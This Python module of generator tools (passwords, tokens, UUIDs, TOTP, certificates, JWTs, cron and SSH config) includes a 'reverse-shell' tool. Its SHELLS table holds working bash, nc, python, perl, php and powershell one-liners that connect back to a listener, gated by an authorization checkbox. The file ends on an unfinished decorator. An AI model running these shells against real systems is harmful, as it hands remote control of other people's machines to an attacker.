import base64
import hashlib
import hmac
import json
import math
import os
import re
import secrets
import string
import time
import uuid as uuid_lib
from datetime import UTC, datetime

from ..external import call
from ..state import OUTPUT
from ..tool import (
    ToolError,
    choice,
    file,
    line,
    number,
    path,
    required,
    size,
    table,
    text,
    tool,
)

COMMON_PASSWORDS = {"123456", "password", "123456789", "12345678", "qwerty", "abc123", "111111", "123123", "admin", "letmein",
                    "welcome", "iloveyou", "monkey", "dragon", "football", "1234567890", "qwertz", "password1", "000000", "sunshine"}

@tool("password", "key", "Password generator", "generate", "Cryptographically strong passwords", line("length", "Length", "24"),
      choice("charset", "Characters", "letters+digits+symbols", "letters+digits", "digits", "hex"), line("count", "Count", "5"))
def password(length, charset, count):
    n, c = number(length, "Length", 4, 256), number(count, "Count", 1, 50)
    chars = {"letters+digits+symbols": string.ascii_letters + string.digits + "!#$%&*+-=?@^_~",
             "letters+digits": string.ascii_letters + string.digits, "digits": string.digits, "hex": "0123456789abcdef"}[charset]
    out = ["".join(secrets.choice(chars) for _ in range(n)) for _ in range(c)]
    return "\n".join(out) + f"\n\n{n * math.log2(len(chars)):.0f} bits of entropy each"

@tool("password-strength", "strength", "Password strength", "generate", "Estimated entropy and crack time (the password never leaves your machine)",
      line("password", "Password"))
def password_strength(password):
    p = required(password, "password")
    pool = sum(n for pattern, n in ((r"[a-z]", 26), (r"[A-Z]", 26), (r"\d", 10), (r"[^\w]", 33), (r"[^\x00-\x7f]", 100)) if re.search(pattern, p))
    bits = len(p) * math.log2(max(pool, 2))
    issues = []
    if p.lower() in COMMON_PASSWORDS:
        bits, issues = 5, ["one of the most common passwords"]
    if re.search(r"(.)\1{2,}", p):
        bits *= 0.8
        issues.append("repeated characters")
    if re.search(r"(0123|1234|2345|3456|4567|5678|6789|abcd|qwer|asdf|zxcv)", p.lower()):
        bits *= 0.75
        issues.append("sequence or keyboard pattern")
    if re.search(r"(19|20)\d\d", p):
        bits *= 0.9
        issues.append("a year")
    secs = 2 ** bits / 1e10
    crack = next((f"{secs / s:.0f} {u}" for s, u in ((31_536_000 * 1e6, "million years"), (31_536_000, "years"), (86_400, "days"),
                                                     (3600, "hours"), (60, "minutes")) if secs >= s), f"{secs:.1f} seconds")
    level = "weak" if bits < 40 else "fair" if bits < 60 else "strong" if bits < 80 else "very strong"
    out = table([("length", len(p)), ("estimated entropy", f"{bits:.0f} bits"), ("rating", level), ("crack time at 10 billion/s", crack)])
    return out + ("\n\nWeakened by: " + ", ".join(issues) if issues else "")

def uuid7() -> uuid_lib.UUID:
    ms = int(time.time() * 1000)
    r = int.from_bytes(os.urandom(10), "big")
    return uuid_lib.UUID(int=(ms << 80) | (0x7 << 76) | (((r >> 64) & 0xFFF) << 64) | (0b10 << 62) | (r & ((1 << 62) - 1)))

@tool("uuid", "id", "UUID generator", "generate", "v4 (random), v7 (time-ordered), v5 (from a name)",
      choice("version", "Version", "v4", "v7", "v5"), line("count", "Count", "5"), line("name", "Name (for v5)"))
def uuid(version, count, name):
    n = number(count, "Count", 1, 100)
    if version == "v5":
        return str(uuid_lib.uuid5(uuid_lib.NAMESPACE_DNS, required(name, "name")))
    return "\n".join(str(uuid7() if version == "v7" else uuid_lib.uuid4()) for _ in range(n))

@tool("token", "token", "Random token", "generate", "For API keys, secrets, salts", line("bytes", "Bytes", "32"),
      choice("format", "Format", "hex", "url-safe", "base32"))
def token(bytes, format):
    b = secrets.token_bytes(number(bytes, "Bytes", 4, 512))
    return {"hex": b.hex(), "url-safe": base64.urlsafe_b64encode(b).rstrip(b"=").decode(), "base32": base64.b32encode(b).rstrip(b"=").decode()}[format]

def qr_matrix(payload: str):
    import qrcode
    import qrcode.constants

    q = qrcode.QRCode(border=2, error_correction=qrcode.constants.ERROR_CORRECT_M)
    q.add_data(payload)
    q.make(fit=True)
    m = q.get_matrix()
    half = {(True, True): "█", (True, False): "▀", (False, True): "▄", (False, False): " "}
    rows = ["".join(half[(m[y][x], m[y + 1][x] if y + 1 < len(m) else False)] for x in range(len(m[0]))) for y in range(0, len(m), 2)]
    return q, "\n".join(rows)

def wifi_escape(v: str) -> str:
    return re.sub(r'([\\;,:"])', r"\\\1", v)

@tool("wifi-qr", "beacon", "Wi-Fi QR code", "generate", "Guests join your network by scanning, no typing (nothing is saved to disk)",
      line("ssid", "Network name"), line("password", "Password"), choice("security", "Security", "WPA/WPA2/WPA3", "WEP", "none"),
      choice("hidden", "Hidden network", "no", "yes"))
def wifi_qr(ssid, password, security, hidden):
    name = required(ssid, "network name")
    kind = {"WPA/WPA2/WPA3": "WPA", "WEP": "WEP", "none": "nopass"}[security]
    if kind != "nopass" and not password:
        raise ToolError("Missing: password (or pick security: none)")
    if kind == "WPA" and not 8 <= len(password) <= 63:
        raise ToolError("A WPA password is 8 to 63 characters")
    payload = f"WIFI:T:{kind};S:{wifi_escape(name)};" + (f"P:{wifi_escape(password)};" if kind != "nopass" else "") + ("H:true;" if hidden == "yes" else "") + ";"
    _, art = qr_matrix(payload)
    return art + f"\n\nnetwork: {name} · {security}" + (" · hidden" if hidden == "yes" else "")

@tool("totp", "pin", "TOTP code", "generate", "The current 2FA code for a secret you own, to test an authenticator setup",
      line("secret", "Base32 secret"), choice("digits", "Digits", "6", "8"), line("period", "Period (s)", "30"))
def totp(secret, digits, period):
    import hashlib
    import hmac
    import struct

    s = re.sub(r"\s", "", required(secret, "secret")).upper()
    try:
        key = base64.b32decode(s + "=" * (-len(s) % 8))
    except ValueError:
        raise ToolError("The secret is not valid Base32 (letters A–Z and digits 2–7)") from None
    p, d = number(period, "Period", 10, 300), int(digits)
    now = time.time()
    rows = []
    for shift in (-1, 0, 1):
        counter = int(now // p) + shift
        h = hmac.new(key, struct.pack(">Q", counter), hashlib.sha1).digest()
        o = h[-1] & 15
        code = (struct.unpack(">I", h[o:o + 4])[0] & 0x7FFFFFFF) % 10 ** d
        rows.append(({-1: "previous", 0: "current", 1: "next"}[shift], str(code).zfill(d)))
    return table(rows) + f"\n\n{int(p - now % p)} s left for the current code"

WORDS = ("acid amber anchor apple arrow aspen atlas attic autumn badge bamboo banjo barrel basil beacon bench birch biscuit blanket "
         "blossom bonfire border bottle branch breeze brick bridge bronze bucket cabin cactus camera candle canvas canyon carbon carpet "
         "castle cedar cellar chalk cherry chimney cider circle cliff clover cobalt comet compass copper coral cotton crater crayon "
         "crystal cypress dagger desert diesel dinner dolphin domino dragon drift eagle echo ember engine falcon feather fennel ferry "
         "fiddle flint forest fossil fountain garden garlic geyser ginger glacier granite gravel harbor harvest hazel helmet hermit "
         "honey horizon icicle island ivory jacket jasmine jungle kettle kiwi ladder lagoon lantern lemon lilac linen lizard locket "
         "lumber magnet mango maple marble meadow meteor mirror mosaic motor mountain muffin nectar needle nickel noodle oasis ocean "
         "olive onyx orbit orchid otter oyster paddle pebble pepper piano pillow pilot planet plaster pocket pollen poppy prairie "
         "pumpkin quartz quiver rabbit radar raven ribbon river rocket saddle salmon satchel scarf sequoia shadow shovel signal silver "
         "sketch socket spiral spruce statue stone summit sunset swallow tablet thunder timber tinsel tomato torch tulip tunnel "
         "turtle umbrella valley velvet violin walnut wander whisker willow window winter wizard yarrow zephyr").split()

@tool("passphrase", "phrase", "Passphrase generator", "generate", "Several random words: easy to type, hard to guess",
      line("words", "Words", "6"), line("count", "Count", "5"), choice("separator", "Separator", "-", "space", ".", "none"))
def passphrase(words, count, separator):
    n, c = number(words, "Words", 3, 12), number(count, "Count", 1, 30)
    sep = {"space": " ", "none": ""}.get(separator, separator)
    out = [sep.join(secrets.choice(WORDS) for _ in range(n)) for _ in range(c)]
    return "\n".join(out) + f"\n\n{n * math.log2(len(WORDS)):.0f} bits of entropy each ({len(WORDS)} word list)"

@tool("check-digit", "audit", "IBAN and card number check", "generate", "Validate an IBAN or a Luhn number (cards, IMEI) and show the check digit",
      line("value", "IBAN, card number or IMEI"))
def check_digit(value):
    v = re.sub(r"[\s-]", "", required(value, "number")).upper()
    if re.fullmatch(r"[A-Z]{2}\d{2}[A-Z0-9]{10,30}", v):
        n = int("".join(str(int(c, 36)) for c in v[4:] + v[:4]))
        ok = n % 97 == 1
        grouped = " ".join(v[i:i + 4] for i in range(0, len(v), 4))
        return table([("type", "IBAN"), ("country", v[:2]), ("check digits", v[2:4]), ("length", len(v)),
                      ("formatted", grouped), ("result", "VALID" if ok else "INVALID checksum")])
    if not v.isdigit():
        raise ToolError("Expected digits (card, IMEI) or an IBAN starting with a country code")

    def luhn_sum(digits):
        return sum(d if i % 2 == 0 else (d * 2 - 9 if d * 2 > 9 else d * 2) for i, d in enumerate(map(int, reversed(digits))))

    ok = luhn_sum(v) % 10 == 0
    expected = (10 - luhn_sum(v[:-1] + "0") % 10) % 10
    brand = next((b for p, b in (("4", "Visa"), ("5", "Mastercard"), ("2", "Mastercard"), ("34", "Amex"), ("37", "Amex"), ("6", "Discover/other"))
                  if v.startswith(p)), "unknown") if len(v) in (13, 15, 16, 19) else ("IMEI" if len(v) == 15 else "unknown")
    return table([("type", "Luhn number"), ("length", len(v)), ("looks like", brand), ("check digit", f"{v[-1]} (expected {expected})"),
                  ("result", "VALID" if ok else "INVALID checksum")])

FIRST = ["Anna", "Bence", "Chloe", "Dávid", "Emma", "Felix", "Gréta", "Hugo", "Ida", "Jonas", "Kata", "Liam", "Mira", "Noah", "Olivia",
         "Péter", "Réka", "Sofia", "Tamás", "Una", "Viktor", "Zoé", "Aisha", "Kenji", "Lucía", "Mateo", "Priya", "Yusuf"]
LAST = ["Kovács", "Nagy", "Smith", "Müller", "García", "Rossi", "Novák", "Szabó", "Tanaka", "Kim", "Dubois", "Silva", "Horváth",
        "Johnson", "Fischer", "Varga", "Kowalski", "Ivanova", "Nguyen", "Brown"]
CITIES = ["Budapest", "Debrecen", "Szeged", "Vienna", "Berlin", "Lisbon", "Tokyo", "Toronto", "Oslo", "Madrid", "Prague", "Dublin"]

@tool("mac-address", "mimic", "MAC address maker", "generate", "Random locally administered MAC addresses in every notation, optionally keeping a vendor prefix",
      line("count", "How many", "5"), line("prefix", "Keep vendor prefix (optional)"), choice("kind", "Kind", "unicast", "multicast"))
def mac_address(count, prefix, kind):
    n = number(count, "how many", 1, 100)
    p = re.sub(r"[^0-9a-fA-F]", "", prefix or "").lower()
    if p and (len(p) % 2 or len(p) > 10):
        raise ToolError("Prefix: 1 to 5 whole bytes, like 00:1a:2b")
    rows = []
    for _ in range(n):
        raw = bytearray(bytes.fromhex(p) + secrets.token_bytes(6 - len(p) // 2))
        if not p:
            raw[0] = (raw[0] | 0x02) & 0xFE | (kind == "multicast")
        h = raw.hex()
        rows.append((":".join(h[i:i + 2] for i in range(0, 12, 2)), "-".join(h[i:i + 2] for i in range(0, 12, 2)).upper(),
                     ".".join(h[i:i + 4] for i in range(0, 12, 4)), h))
    note = "vendor prefix kept" if p else "locally administered bit set, so it never clashes with a real vendor's address"
    return f"{note}\n\n" + table(rows, ("Linux / macOS", "Windows", "Cisco", "plain"))

CROCKFORD = "0123456789ABCDEFGHJKMNPQRSTVWXYZ"
NANO = "_-0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"

def _ulid(ms: int) -> str:
    n = (ms << 80) | int.from_bytes(secrets.token_bytes(10), "big")
    return "".join(CROCKFORD[(n >> (5 * i)) & 31] for i in range(25, -1, -1))

@tool("self-signed", "kiln", "Self-signed certificate", "generate", "A certificate and key for a home server or test site (names and IPs in SAN), with openssl; the key is saved with owner-only access",
      line("names", "Names and IPs, comma separated (first = common name)", "server.lan, 192.168.1.10"), line("days", "Valid for days", "825"),
      choice("key", "Key", "ec-p256", "rsa-3072", "ed25519"))
def self_signed(names, days, key):
    import ipaddress

    items = [n.strip() for n in required(names, "names").split(",") if n.strip()]
    san = []
    for n in items:
        try:
            san.append(f"IP:{ipaddress.ip_address(n)}")
        except ValueError:
            if not re.fullmatch(r"(\*\.)?[A-Za-z0-9]([A-Za-z0-9-]{0,62})(\.[A-Za-z0-9]([A-Za-z0-9-]{0,62}))*", n):
                raise ToolError(f"Not a host name or IP: {n}") from None
            san.append(f"DNS:{n}")
    d = number(days, "days", 1, 3650)
    folder = OUTPUT / "self-signed" / time.strftime("%Y%m%d-%H%M%S")
    folder.mkdir(parents=True, exist_ok=True)
    crt, kf = folder / "cert.pem", folder / "key.pem"
    algo = {"ec-p256": ["-newkey", "ec", "-pkeyopt", "ec_paramgen_curve:P-256"], "rsa-3072": ["-newkey", "rsa:3072"], "ed25519": ["-newkey", "ed25519"]}[key]
    call("openssl", ["req", "-x509", *algo, "-nodes", "-sha256", "-days", str(d), "-keyout", str(kf), "-out", str(crt),
                     "-subj", "/CN=" + items[0], "-addext", "subjectAltName=" + ",".join(san), "-addext", "basicConstraints=critical,CA:FALSE",
                     "-addext", "extendedKeyUsage=serverAuth"], timeout=60)
    os.chmod(kf, 0o600)
    fp = call("openssl", ["x509", "-in", str(crt), "-noout", "-fingerprint", "-sha256"], timeout=30).strip().partition("=")[2]
    rows = [("certificate", str(crt)), ("key", f"{kf} (only you can read it)"), ("names", ", ".join(san)), ("valid", f"{d} days"),
            ("key type", key), ("SHA-256", fp)]
    note = "\n\nBrowsers warn until you trust it; compare the SHA-256 above when they ask."
    if d > 825:
        note += "\nOver 825 days: some browsers and Apple devices refuse such long certificates."
    return table(rows) + note

EDITOR_PRESETS = {
    "python": [("*.py", "space", 4), ("*.{toml,cfg,ini}", "space", 4), ("*.{yml,yaml,json}", "space", 2)],
    "web": [("*.{js,jsx,ts,tsx,mjs,cjs,css,scss,html,vue,svelte}", "space", 2), ("*.{json,yml,yaml}", "space", 2)],
    "go": [("*.go", "tab", 0), ("*.{yml,yaml,json}", "space", 2)],
    "rust": [("*.rs", "space", 4), ("*.toml", "space", 4), ("*.{yml,yaml,json}", "space", 2)],
    "shell": [("*.{sh,bash,zsh}", "space", 4), ("*.{yml,yaml,json}", "space", 2)],
}



def _apr1(password: bytes, salt: bytes) -> str:
    ctx = hashlib.md5(password + b"$apr1$" + salt)
    final = hashlib.md5(password + salt + password).digest()
    i = len(password)
    while i > 0:
        ctx.update(final[:min(16, i)])
        i -= 16
    i = len(password)
    while i:
        ctx.update(bytes([0]) if i & 1 else password[:1])
        i >>= 1
    final = ctx.digest()
    for n in range(1000):
        c = hashlib.md5()
        c.update(password if n & 1 else final[:16])
        if n % 3:
            c.update(salt)
        if n % 7:
            c.update(password)
        c.update(final[:16] if n & 1 else password)
        final = c.digest()
    itoa = "./0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"
    out = ""
    for a, b, c in ((0, 6, 12), (1, 7, 13), (2, 8, 14), (3, 9, 15), (4, 10, 5)):
        v = (final[a] << 16) | (final[b] << 8) | final[c]
        for _ in range(4):
            out += itoa[v & 0x3f]
            v >>= 6
    v = final[11]
    out += itoa[v & 0x3f] + itoa[(v >> 6) & 0x3f]
    return f"$apr1${salt.decode()}${out}"


@tool("htpasswd-make", "wicket", "htpasswd line", "generate",
      "Make a line for an Apache/nginx .htpasswd file: the apr1 (MD5) or SHA-1 format. Audit an existing file with the security htpasswd tool",
      line("user", "Username"), text("password", "Password"), choice("algo", "Format", "apr1 (MD5)", "SHA-1"))
def htpasswd(user, password, algo):
    u = required(user, "username")
    if ":" in u:
        raise ToolError("A username cannot contain a colon")
    pw = required(password, "password").encode()
    if algo.startswith("SHA"):
        digest = base64.b64encode(hashlib.sha1(pw).digest()).decode()
        return f"{u}:{{SHA}}{digest}"
    salt = "".join(secrets.choice("./0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz") for _ in range(8))
    return f"{u}:{_apr1(pw, salt.encode())}"


@tool("jwt-sign", "notary", "Mint a JWT", "generate",
      "Build and sign a JSON Web Token with HMAC (HS256/384/512) for testing your own API — paste a claims object and a secret",
      text("claims", "Claims as JSON", '{"sub": "test", "role": "admin"}'), text("secret", "Signing secret"),
      choice("alg", "Algorithm", "HS256", "HS384", "HS512"))
def jwt_sign(claims, secret, alg):
    try:
        payload = json.loads(required(claims, "claims"))
    except json.JSONDecodeError as e:
        raise ToolError(f"Claims must be valid JSON: {e}") from None
    if not isinstance(payload, dict):
        raise ToolError("Claims must be a JSON object, e.g. {\"sub\": \"x\"}")
    sec = required(secret, "secret").encode()
    digestmod = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}[alg]

    def b64(b):
        return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
    header = b64(json.dumps({"alg": alg, "typ": "JWT"}, separators=(",", ":")).encode())
    body = b64(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{header}.{body}".encode()
    sig = b64(hmac.new(sec, signing_input, digestmod).digest())
    return f"{header}.{body}.{sig}\n\nVerify or decode it with the jwt tool. Anyone with the secret can forge tokens — use a long, random one."


@tool("basic-auth", "credential", "HTTP Basic auth", "generate",
      "Build an Authorization: Basic header from a username and password, and decode one back — for API testing",
      text("data", "user:pass, or a Base64 string to decode"), choice("mode", "Direction", "encode", "decode"))
def basic_auth(data, mode):
    s = required(data, "input").strip()
    if mode == "decode":
        token = s.split()[-1]
        try:
            dec = base64.b64decode(token, validate=True).decode(errors="replace")
        except Exception:
            raise ToolError("That is not a valid Base64 Basic-auth token") from None
        user, _, pw = dec.partition(":")
        return f"user: {user}\npassword: {pw}"
    if ":" not in s:
        raise ToolError("Give it as user:pass")
    token = base64.b64encode(s.encode()).decode()
    return f"Authorization: Basic {token}\n\ncurl -H 'Authorization: Basic {token}' https://example.com"


SHELLS = {
    "bash": "bash -i >& /dev/tcp/{h}/{p} 0>&1",
    "bash (base64)": "echo {b64}|base64 -d|bash",
    "sh": "sh -i >& /dev/tcp/{h}/{p} 0>&1",
    "nc (mkfifo)": "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc {h} {p} >/tmp/f",
    "python": "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{h}\",{p}));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'",
    "perl": "perl -e 'use Socket;$i=\"{h}\";$p={p};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'",
    "php": "php -r '$s=fsockopen(\"{h}\",{p});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "powershell": "powershell -nop -c \"$c=New-Object Net.Sockets.TCPClient('{h}',{p});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{;$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([text.encoding]::ASCII).GetBytes($r);$s.Write($sb,0,$sb.Length);$s.Flush()}}\"",
}


@tool("reverse-shell", "callback", "Reverse shell lines", "generate",
      "Reverse-shell one-liners for a listener you control, in the main languages — for authorized penetration testing. Start a listener with: nc -lvnp <port>",
      line("host", "Your listener IP (LHOST)", "10.0.0.1"), line("port", "Your listener port (LPORT)", "4444"),
      choice("shell", "Language", *SHELLS), choice("allowed", "This is for a system I am authorized to test", "no", "yes"))
def reverse_shell(host, port, shell, allowed):
    if allowed != "yes":
        raise ToolError("Reverse shells are for authorized tests only. Set the permission field to yes to confirm.")
    h = required(host, "host").strip()
    if not re.fullmatch(r"[A-Za-z0-9.\-:]+", h):
        raise ToolError("Host should be an IP or name")
    p = required(port, "port").strip()
    if not p.isdigit() or not 1 <= int(p) <= 65535:
        raise ToolError("Port must be 1-65535")
    tmpl = SHELLS[shell]
    if "{b64}" in tmpl:
        payload = base64.b64encode(f"bash -i >& /dev/tcp/{h}/{p} 0>&1".encode()).decode()
        line_out = tmpl.format(b64=payload)
    else:
        line_out = tmpl.replace("{h}", h).replace("{p}", p)
    return f"Listener:  nc -lvnp {p}\n\n{shell}:\n{line_out}\n\nFor authorized testing only."


@tool("secret-split", "shards", "Split a secret", "generate",
      "Split a secret into several random shares that reveal nothing on their own and only reconstruct it when XORed all together (a simple all-or-nothing scheme)",
      text("data", "The secret, or shares (hex) to recombine"), line("shares", "How many shares to make", "3"),
      choice("mode", "Mode", "split", "combine"))
def secret_split(data, shares, mode):
    s = required(data, "input")
    if mode == "combine":
        parts = [bytes.fromhex(x.strip()) for x in s.split() if x.strip()]
        if len(parts) < 2 or len({len(p) for p in parts}) != 1:
            raise ToolError("Give two or more equal-length hex shares, one per line")
        import functools
        out = functools.reduce(lambda x, y: bytes(a ^ b for a, b in zip(x, y)), parts)
        try:
            return "Recombined secret:\n\n" + out.decode()
        except UnicodeDecodeError:
            return "Recombined bytes (not text):\n\n" + out.hex()
    try:
        n = int(shares)
    except ValueError:
        raise ToolError("Shares must be a whole number") from None
    if not 2 <= n <= 16:
        raise ToolError("Make between 2 and 16 shares")
    import functools
    data_bytes = s.encode()
    rand = [secrets.token_bytes(len(data_bytes)) for _ in range(n - 1)]
    last = bytes(b ^ functools.reduce(lambda x, y: x ^ y, (r[i] for r in rand), 0) for i, b in enumerate(data_bytes))
    all_shares = rand + [last]
    return (f"{n} shares (all are needed to recover the secret):\n\n" + "\n".join(sh.hex() for sh in all_shares) +
            "\n\nRecombine with: secret-split mode=combine, pasting every share.")


def _cron_field(val, lo, hi, label):
    val = val.strip() or "*"
    for part in val.split(","):
        if part == "*":
            continue
        m = re.fullmatch(r"(\*|\d+)(?:-(\d+))?(?:/(\d+))?", part)
        if not m:
            raise ToolError(f"{label}: '{part}' is not a valid cron term")
        for g in (m[1], m[2]):
            if g and g != "*" and not (lo <= int(g) <= hi):
                raise ToolError(f"{label}: {g} is out of range ({lo}-{hi})")
    return val


@tool("cron-make", "metronome", "Build a cron line", "generate",
      "Assemble a crontab schedule from its five fields, checking each is in range — minute, hour, day of month, month, day of week",
      line("minute", "Minute (0-59)", "0"), line("hour", "Hour (0-23)", "*"), line("dom", "Day of month (1-31)", "*"),
      line("month", "Month (1-12)", "*"), line("dow", "Day of week (0-6, 0=Sun)", "*"))
def cron_make(minute, hour, dom, month, dow):
    fields = [_cron_field(minute, 0, 59, "minute"), _cron_field(hour, 0, 23, "hour"),
              _cron_field(dom, 1, 31, "day of month"), _cron_field(month, 1, 12, "month"),
              _cron_field(dow, 0, 7, "day of week")]
    expr = " ".join(fields)
    return f"{expr}  /path/to/command\n\nTest it at crontab.guru. Add with: crontab -e"


@tool("ssh-config", "concierge", "SSH config entry", "generate",
      "Build a ~/.ssh/config Host block so you can connect with a short name instead of a long command line",
      line("alias", "Short name you will type", "myserver"), line("hostname", "Host or IP", "203.0.113.10"),
      line("user", "Username", "root"), line("port", "Port", "22"), line("identityfile", "Key file (optional)", "~/.ssh/id_ed25519"))
def ssh_config(alias, hostname, user, port, identityfile):
    a = required(alias, "alias").strip()
    if " " in a:
        raise ToolError("The alias cannot contain spaces")
    if not port.strip().isdigit() or not 1 <= int(port) <= 65535:
        raise ToolError("Port must be 1-65535")
    lines = [f"Host {a}", f"    HostName {required(hostname, 'hostname').strip()}",
             f"    User {required(user, 'user').strip()}", f"    Port {port.strip()}"]
    if identityfile.strip():
        lines.append(f"    IdentityFile {identityfile.strip()}")
    return "\n".join(lines) + f"\n\nAppend to ~/.ssh/config, then: ssh {a}"


@tool("nanoid", "mote", "Generate a Nano ID", "generate",
      "A compact, URL-safe random id (Nano ID) — shorter than a UUID and safe in links and filenames",
      line("length", "Length", "21"), line("count", "How many", "1"))
def nanoid(length, count):
    alphabet = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz_-"
    try:
        n, c = int(length), int(count)
    except ValueError:
        raise ToolError("Length and count must be whole numbers") from None
    if not 1 <= n <= 256 or not 1 <= c <= 500:
        raise ToolError("Length 1-256, count 1-500")
    return "\n".join("".join(secrets.choice(alphabet) for _ in range(n)) for _ in range(c))


@tool("random-bytes", "chaff", "Random bytes", "generate",
      "Cryptographically random bytes in the form you need — hex, Base64 or URL-safe Base64 — for keys, salts and nonces",
      line("count", "How many bytes", "32"), choice("format", "Format", "hex", "base64", "base64url"))
def random_bytes(count, format):
    try:
        n = int(count)
    except ValueError:
        raise ToolError("Count must be a whole number") from None
    if not 1 <= n <= 4096:
        raise ToolError("Between 1 and 4096 bytes")
    raw = secrets.token_bytes(n)
    if format == "hex":
        return raw.hex()
    if format == "base64url":
        return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()
    return base64.b64encode(raw).decode()


@tool("uuid5", "heritage", "Deterministic UUID (v5)", "generate",
      "A UUID that is always the same for the same name — version 5, derived from a namespace and a name, for stable ids",
      choice("namespace", "Namespace", "DNS", "URL", "OID", "X500"), line("name", "Name", "example.com"))
def uuid5(namespace, name):
    ns = {"DNS": uuid_lib.NAMESPACE_DNS, "URL": uuid_lib.NAMESPACE_URL, "OID": uuid_lib.NAMESPACE_OID,
          "X500": uuid_lib.NAMESPACE_X500}[namespace]
    return str(uuid_lib.uuid5(ns, required(name, "name")))


@tool("slugify", "sluice", "Make a URL slug", "generate",
      "Turn a title into a clean URL slug — lowercase, accents removed, spaces and punctuation collapsed to single hyphens",
      line("data", "Title or phrase", "Héllo, World! 2026"))
def slugify(data):
    import unicodedata
    s = unicodedata.normalize("NFKD", required(data, "text")).encode("ascii", "ignore").decode()
    s = re.sub(r"[^a-zA-Z0-9]+", "-", s).strip("-").lower()
    if not s:
        raise ToolError("Nothing left after cleaning — try a different phrase")
    return s


@tool("password-batch", "muster3", "Batch of passwords", "generate",
      "Generate several strong random passwords at once — for provisioning accounts or seeding a password manager",
      line("length", "Length", "16"), line("count", "How many", "10"), choice("symbols", "Include symbols", "yes", "no"))
def password_batch(length, count, symbols):
    try:
        n, c = int(length), int(count)
    except ValueError:
        raise ToolError("Length and count must be whole numbers") from None
    if not 8 <= n <= 128 or not 1 <= c <= 200:
        raise ToolError("Length 8-128, count 1-200")
    chars = string.ascii_letters + string.digits + ("!@#$%^&*-_=+?" if symbols == "yes" else "")
    return "\n".join("".join(secrets.choice(chars) for _ in range(n)) for _ in range(c))


@tool("serial-key", "activation", "License key", "generate",
      "Generate a formatted product/license key in grouped blocks, like ABCD-EFGH-JKLM-NPQR",
      line("groups", "Number of groups", "4"), line("size", "Characters per group", "4"), line("count", "How many keys", "1"))
def serial_key(groups, size, count):
    try:
        g, sz, c = int(groups), int(size), int(count)
    except ValueError:
        raise ToolError("Groups, size and count must be whole numbers") from None
    if not 1 <= g <= 10 or not 2 <= sz <= 8 or not 1 <= c <= 200:
        raise ToolError("Groups 1-10, size 2-8, count 1-200")
    alphabet = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
    return "\n".join("-".join("".join(secrets.choice(alphabet) for _ in range(sz)) for _ in range(g)) for _ in range(c))


@tool("numeric-pin", "digit", "Numeric PIN", "generate",
      "Generate a random numeric PIN of a chosen length, avoiding obvious sequences and repeats",
      line("length", "Digits", "6"), line("count", "How many", "1"))
def pin(length, count):
    try:
        n, c = int(length), int(count)
    except ValueError:
        raise ToolError("Length and count must be whole numbers") from None
    if not 3 <= n <= 12 or not 1 <= c <= 200:
        raise ToolError("Length 3-12, count 1-200")
    out = []
    while len(out) < c:
        p = "".join(secrets.choice("0123456789") for _ in range(n))
        if len(set(p)) == 1:
            continue
        if p in "01234567890123456789" or p in "98765432109876543210":
            continue
        out.append(p)
    return "\n".join(out)


@tool("random-ip", "scatter", "Random IP addresses", "generate",
      "Generate random IPv4 addresses, optionally from inside a given subnet — useful test data for logs and allow-lists",
      line("count", "How many", "5"), line("cidr", "Inside this subnet (optional)", ""))
def random_ip(count, cidr):
    import ipaddress
    import random
    try:
        c = int(count)
    except ValueError:
        raise ToolError("Count must be a whole number") from None
    if not 1 <= c <= 1000:
        raise ToolError("Count 1-1000")
    if cidr.strip():
        try:
            net = ipaddress.ip_network(cidr.strip(), strict=False)
        except ValueError:
            raise ToolError("Not a valid CIDR block") from None
        lo, hi = int(net.network_address), int(net.broadcast_address)
        return "\n".join(str(ipaddress.ip_address(random.randint(lo, hi))) for _ in range(c))
    return "\n".join(".".join(str(random.randint(0, 255)) for _ in range(4)) for _ in range(c))


@tool("hosts-block", "quarantine", "Blocklist entries", "generate",
      "Turn a list of domains into /etc/hosts or Pi-hole block entries that point them at a dead address",
      text("data", "Domains, one per line"), choice("target", "Point them at", "0.0.0.0", "127.0.0.1"))
def hosts_block(data, target):
    domains = [d.strip().lower() for d in required(data, "domains").splitlines() if d.strip()]
    clean = []
    for d in domains:
        d = re.sub(r"^https?://", "", d).split("/")[0]
        if re.fullmatch(r"[a-z0-9.-]+\.[a-z]{2,}", d):
            clean.append(d)
    if not clean:
        raise ToolError("No valid domains found")
    return "\n".join(f"{target} {d}" for d in dict.fromkeys(clean))


@tool("sequence", "ramp", "Number sequence", "generate",
      "Generate an arithmetic sequence from a start value, a step and a count",
      line("start", "Start", "0"), line("step", "Step", "5"), line("count", "Count", "10"),
      choice("sep", "Separator", "newline", "comma", "space"))
def sequence(start, step, count, sep):
    try:
        a = float(required(start, "start"))
        s = float(required(step, "step"))
    except ValueError:
        raise ToolError("Start and step must be numbers") from None
    n = number(count, "count", 1, 100000)
    vals = [a + s * i for i in range(n)]
    out = [str(int(v)) if v == int(v) else f"{v:g}" for v in vals]
    joiner = {"newline": "\n", "comma": ", ", "space": " "}[sep]
    return joiner.join(out)


@tool("color-gradient", "rainbow", "Colour gradient", "generate",
      "Generate a list of hex colours stepping evenly from one colour to another",
      line("a", "From (#rrggbb)", "#ff0000"), line("b", "To (#rrggbb)", "#0000ff"), line("steps", "Steps", "5"))
